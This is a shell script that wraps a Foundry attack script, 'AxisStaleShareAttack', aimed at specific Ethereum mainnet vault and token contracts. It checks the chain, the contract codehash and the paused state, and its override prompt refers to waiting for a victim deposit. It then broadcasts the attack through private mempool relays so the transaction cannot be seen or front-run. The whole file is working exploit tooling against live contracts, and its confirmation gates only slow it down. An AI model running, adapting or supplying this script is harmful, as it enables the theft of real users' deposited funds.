#!/usr/bin/env bash
# EX-03 private-mempool submission wrapper — Ethereum mainnet (chain id 1).
# VERDICT: NO-GO. Default is refusal/preflight; requires explicit confirmations.
# Ethereum private mempool options: Flashbots Protect (REDACTED),
# MEV Blocker (https://rpc.mevblocker.io), bloXroute, Merkle, Titan.
# Never put keys in files; PRIVATE_KEY and PRIVATE_RPC_URL come from env.
set -euo pipefail
cd "$(dirname "$0")"

: "${RPC_URL:?set RPC_URL to a standard Ethereum RPC for preflight (no key in file)}"
: "${PRIVATE_KEY:?set PRIVATE_KEY in env only (never commit)}"
[ "${CONFIRM_BROADCAST:-NO}" = "YES" ] || { echo "ABORT: set CONFIRM_BROADCAST=YES" >&2; exit 1; }
[ "${CONFIRM_NO_GO_OVERRIDE:-NO}" = "YES" ] || { echo "ABORT: EX-03 is NO-GO; set CONFIRM_NO_GO_OVERRIDE=YES only after observing a victim deposit and accepting capital risk" >&2; exit 1; }

PRIVATE_RPC_URL="${PRIVATE_RPC_URL:-REDACTED}"
VAULT=0xEB892628D1E58BC475A6dCB7F5dBC4F591632AA4
USDX=0xa1fA7777974312f7d801A8880714a218F76233f8
IMPL=0x1D8191c20c06c5628f1a977bc6D6aFe7dD541cf2
IMPL_HASH=0x16a19f7582c45b67e1f16271cff626ba183e4c14c8f21ccb8698d649e00766b3
PIN_BLOCK="${PIN_BLOCK:-26682367}"

CHAIN=$(cast chain-id --rpc-url "$RPC_URL")
[ "$CHAIN" = "1" ] || { echo "ABORT: wrong chain id $CHAIN" >&2; exit 1; }
HASH=$(cast keccak "$(cast code "$IMPL" --rpc-url "$RPC_URL")")
[ "$HASH" = "$IMPL_HASH" ] || { echo "ABORT: implementation codehash changed" >&2; exit 1; }
DP=$(cast call "$VAULT" "depositPaused()(bool)" --rpc-url "$RPC_URL" | awk '{print $1}')
UP=$(cast call "$USDX" "paused()(bool)" --rpc-url "$RPC_URL" | awk '{print $1}')
[ "$DP" = "false" ] && [ "$UP" = "false" ] || { echo "ABORT: paused state" >&2; exit 1; }
echo "Preflight OK: Ethereum mainnet chain_id=1, codehash OK, vault/USDx not paused"
echo "Private submission route: PRIVATE_RPC_URL(default REDACTED; alternatives https://rpc.mevblocker.io, bloXroute, Merkle, Titan)"
echo "MODE_ENV=${MODE_ENV:-open} ATTACK_USDX=${ATTACK_USDX:-} REQUEST_ID=${REQUEST_ID:-} MIN_PROFIT_USDX=${MIN_PROFIT_USDX:-}"

: "${MODE_ENV:?set MODE_ENV=open|cancel}"
read -r -p "Type PRIVATE-BROADCAST to send via $PRIVATE_RPC_URL: " ok
[ "$ok" = "PRIVATE-BROADCAST" ] || { echo "aborted"; exit 1; }
MODE="$MODE_ENV" forge script src/AxisStaleShareAttack.s.sol:AxisStaleShareAttack \
  --rpc-url "$PRIVATE_RPC_URL" --broadcast --skip-simulation -vvvv
